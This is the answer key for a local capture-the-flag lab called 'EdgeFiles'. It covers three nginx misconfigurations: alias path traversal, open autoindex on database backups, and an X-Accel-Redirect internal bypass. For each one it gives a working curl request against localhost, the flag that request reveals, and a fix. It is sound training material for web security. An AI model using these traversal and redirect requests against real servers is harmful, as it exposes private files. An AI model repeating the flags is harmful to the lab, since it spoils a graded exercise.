# EdgeFiles — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution edgefiles`.

Start with `bountylab start edgefiles` and open `http://127.0.0.1:18106`.

---

## 1. `nginx-alias-traversal` (high, CWE-22, 350 points)

**Root cause:** `location /files { alias /app/files/; }` - because the
location has no trailing slash, nginx replaces the matched prefix and appends
the rest *without* normalizing it against the alias:

```powershell
curl.exe -s --path-as-is "http://127.0.0.1:18106/files../private/alias-flag.txt"
```

(`--path-as-is` keeps curl from normalizing the `..`.)

```
FLAG(ng1nx_4l14s_tr4v3rs4l_r34ds_4nyth1ng)
```

**Fix:** always match with a trailing slash (`location /files/ { alias /app/files/; }`).

---

## 2. `backup-autoindex` (medium, CWE-548, 250 points)

**Root cause:** `autoindex on` on a folder holding database dumps.

```powershell
curl.exe -s "http://127.0.0.1:18106/backup/"
curl.exe -s "http://127.0.0.1:18106/backup/db-backup.sql"
```

```
FLAG(ng1nx_4ut01nd3x_l34ks_b4ckups)
```

**Fix:** don't serve backups from the web root; turn autoindex off.

---

## 3. `x-accel-internal-bypass` (high, CWE-73, 450 points)

**Root cause:** the app builds `X-Accel-Redirect` from user input, and the
`internal` location serves whatever nginx is told:

```powershell
curl.exe -s "http://127.0.0.1:18106/api/fetch?file=accel-flag.txt"
```

```
FLAG(ng1nx_x_4cc3l_r3d1r3ct_1nt3rn4l_byp4ss)
```

**Fix:** allow-list the files that may be fetched (never concatenate input
into an internal redirect).

---

## Flags

Submit with `bountylab submit edgefiles "<flag>"`.
